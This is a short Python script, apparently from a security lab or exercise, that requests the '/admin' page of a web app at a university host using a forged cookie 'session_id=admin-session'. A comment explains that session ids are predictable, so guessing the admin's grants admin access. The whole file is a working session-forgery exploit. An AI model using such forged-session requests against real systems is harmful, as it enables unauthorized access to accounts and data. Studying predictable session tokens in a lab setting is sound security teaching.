from urllib.request import Request, urlopen

BASE_URL = "https://pebble.dcs.gla.ac.uk:5033"


def get(path, cookie="session_id=admin-session"):
    return urlopen(Request(BASE_URL + path, headers={"Cookie": cookie})).read().decode()


# SESSIONS is just f"{user}-session", so guessing "admin-session" logs us in as admin.
print(get("/admin"))
